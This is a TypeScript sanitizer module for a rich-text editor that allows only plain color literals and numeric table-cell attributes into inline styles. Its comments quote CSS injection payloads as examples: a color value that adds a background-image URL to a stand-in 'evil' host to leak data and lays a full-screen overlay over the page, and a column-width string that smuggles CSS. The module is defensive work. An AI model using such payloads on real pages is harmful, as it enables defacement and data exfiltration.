/**
 * CSS values that may reach an inline `style` attribute.
 *
 * Tiptap's Color extension renders the textStyle mark's `color` attribute as
 * `style="color: ${color}"`, and DOMPurify does not filter CSS. A stored
 * color like `red;background-image:url(https://evil/?d=…);position:fixed;
 * inset:0` therefore became live CSS on the published page: a full-screen
 * overlay and an image request carrying data (CSP `img-src` allows https:).
 * Only plain color literals are kept.
 */

const HEX = /^#(?:[0-9a-fA-F]{3}|[0-9a-fA-F]{4}|[0-9a-fA-F]{6}|[0-9a-fA-F]{8})$/;
const CHANNEL = String.raw`\s*\d{1,3}(?:\.\d+)?%?\s*`;
const ALPHA = String.raw`\s*(?:0|1|0?\.\d+|\d{1,3}%)\s*`;
const RGB = new RegExp(`^rgba?\\((?:${CHANNEL},){2}${CHANNEL}(?:,${ALPHA})?\\)$`, "i");

/** The color if it is a plain hex or rgb()/rgba() literal, else null. */
export function safeCssColor(value: unknown): string | null {
  if (typeof value !== "string") return null;
  const v = value.trim();
  if (v.length > 32) return null;
  return HEX.test(v) || RGB.test(v) ? v : null;
}

/**
 * Rebuild a textStyle mark's attrs keeping only a safe color. Returns null
 * when nothing safe is left (callers drop the mark).
 */
export function safeTextStyleAttrs(attrs: unknown): { color: string } | null {
  if (!attrs || typeof attrs !== "object") return null;
  const color = safeCssColor((attrs as { color?: unknown }).color);
  return color ? { color } : null;
}

const MAX_COL_WIDTH = 5000;

/**
 * A table cell's `colwidth` attr, kept only as an array of finite positive
 * integers. The published renderer sums it into `style="width:…px"`, so a
 * string entry (`"1px;position:fixed;…"`) would otherwise concatenate raw
 * CSS into the page.
 */
export function safeColwidth(value: unknown): number[] | null {
  if (!Array.isArray(value) || value.length === 0 || value.length > 100) return null;
  const out: number[] = [];
  for (const v of value) {
    if (typeof v !== "number" || !Number.isInteger(v) || v <= 0 || v > MAX_COL_WIDTH) return null;
    out.push(v);
  }
  return out;
}

/** Clamp colspan/rowspan to a small positive integer (the table renderer loops over colspan). */
function safeSpan(value: unknown): number {
  const n = typeof value === "number" ? value : Number(value);
  return Number.isInteger(n) && n >= 1 ? Math.min(n, 50) : 1;
}

/** Rebuild tableCell/tableHeader attrs with only safe, numeric values. */
export function safeTableCellAttrs(attrs: unknown): { colspan: number; rowspan: number; colwidth: number[] | null } {
  const a = (attrs && typeof attrs === "object" ? attrs : {}) as Record<string, unknown>;
  return { colspan: safeSpan(a.colspan), rowspan: safeSpan(a.rowspan), colwidth: safeColwidth(a.colwidth) };
}
